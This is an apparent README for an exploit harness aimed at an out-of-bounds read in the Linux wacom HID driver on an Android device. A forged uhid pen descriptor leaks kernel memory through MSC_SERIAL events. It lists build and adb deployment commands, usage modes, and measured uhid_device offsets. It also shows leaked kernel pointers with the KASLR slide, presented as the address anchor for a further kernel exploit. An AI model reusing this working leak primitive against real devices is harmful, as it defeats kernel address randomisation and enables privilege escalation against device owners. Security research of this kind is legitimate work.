# Path B leak harness (wacom ToolSerialNumber OOB read)

Shell-only 32-bit read primitive used as the address anchor for the
deferred-`input_dev` EXP.  A uhid HID device with a forged pen descriptor
makes `wacom_wac_pen_serial_enforce()` extract 32 bits at

```
uhid_device + 88 + 4 * index
```

and emit it as `EV_MSC / MSC_SERIAL` on the pen evdev node.

## Files

| File | Role |
|---|---|
| `gen_rdesc.py` | Host-side descriptor builder (`<index> <out> [--led]`) |
| `leakgen.c` | Device-side harness: CREATE2, probe replies, INPUT2 reports |
| `run-leak.sh` | Device-side runner: node discovery + `evread` |

`evread` (from the wacom OOB read work) prints `MSC_SERIAL` values; it is
deployed to `/data/local/tmp/evread` separately.

## Build and deploy

```bash
make leakgen                      # build/leakgen
adb push build/leakgen /data/local/tmp/leakgen
adb push scripts/leak/run-leak.sh /data/local/tmp/run-leak.sh
python3 scripts/leak/gen_rdesc.py 1096 rdesc_j1096.bin
adb push rdesc_j1096.bin /data/local/tmp/
```

Small files pushed to `/data/local/tmp` have been observed to arrive
truncated in some sessions; verify size or write them via
`base64 -d` over `adb shell`.

## Usage

```bash
# drain mode: probe replies are read from the queue, then 6 INPUT2 reports
adb shell sh /data/local/tmp/run-leak.sh rdesc_j1096.bin 4500

# noread mode: never read the queue; START and the probe request stay
# resident in outq[] (blind GET_REPORT replies by id)
adb shell sh /data/local/tmp/run-leak.sh rdesc_j1096.bin 4500 noread

# content-control self-test: write magic at data[4*index + 2]
adb shell sh /data/local/tmp/run-leak.sh rdesc_j8.bin 4000 drain 0x4d495a41 34
```

## Measured addressing (6.12.58 device build, BTF-verified)

`uhid_device`: `input_buf@80` (`type@80`, `input2.size@84`, `input2.data@86`),
`waitq@4464`, `qlock@4488`, `head@4492`, `tail@4493`, `outq[32]@4496`,
`worker@9216` (`func@9240`), size 9248.

| index | reads | notes |
|---|---|---|
| 8 / 500 / 1000 | `input_buf` payload | magic at `data[4j+2]` read back exactly |
| 1096 / 1097 | `waitq.head.next` low / high | self-pointer `uhid + 0x1178` |
| 1101 | `head \| tail << 8` | queue state oracle |
| 1102 / 1103 | `outq[0]` low / high | NULL when drained, set in noread mode |
| 2288 / 2289 | `worker.func` low / high | `uhid_device_add_worker` |

Verified results on 2026-11-20 (boot slide `0x2a87600000`):

```
j2288/j2289 -> 0xffffffeb084a4a74 = uhid_device_add_worker + slide
j1096/j1097 -> 0xffffff892fc59178 = (uhid + 0x1178) self-pointer
               -> uhid base 0xffffff892fc58000
j1101       -> 0x00000202  (head=2, tail=2, drained)
j1101 noread-> 0x00000002  (head=2, tail=0, two resident events)
j1102 noread-> 0x59ae6000  (outq[0] low, 8k-aligned)
j1103 noread-> 0xffffff88  (outq[0] high)
j1102..1105 (drained) -> no MSC_SERIAL (NULL slots read as zero)
j8/j500/j1000 magic -> exact readback at data[4j+2]
```

Note: the arm64 KASLR displacement takes its low 2 MiB bits from the
physical placement of the image (`arch/arm64/kernel/pi/map_kernel.c`), so a
slide is not necessarily 2 MiB aligned on other boots; always recompute.

High halves are per-cache and boot-stable in practice (kmalloc-16k
`0xffffff89`, kmalloc-8k `0xffffff88`).  Low halves must come from a live
device, since a destroyed device's addresses are meaningless.

`serial[0]` is sticky after a non-zero leak, but an out-of-range report
(InRange=0) clears it in `wacom_wac_pen_report()`, so a device can be
re-armed — the descriptor index, however, is fixed per device.

## Limits

- `wacom_raw_event()` drops reports larger than `WACOM_PKGLEN_MAX` (361),
  so `input2.size` must stay small; the payload copy itself is full-size.
- The pen evdev node is writable only to system/root in practice: a
  shell-domain `EV_LED` write is denied, so kernel-initiated `SET_REPORT`
  cannot be produced from shell.  Use `noread` mode to keep kernel events
  resident in `outq[]` instead.
- `CONFIG_CFI_CLANG=y` on this build: any later use of a leaked pointer as
  a callback target must satisfy the CFI type check.
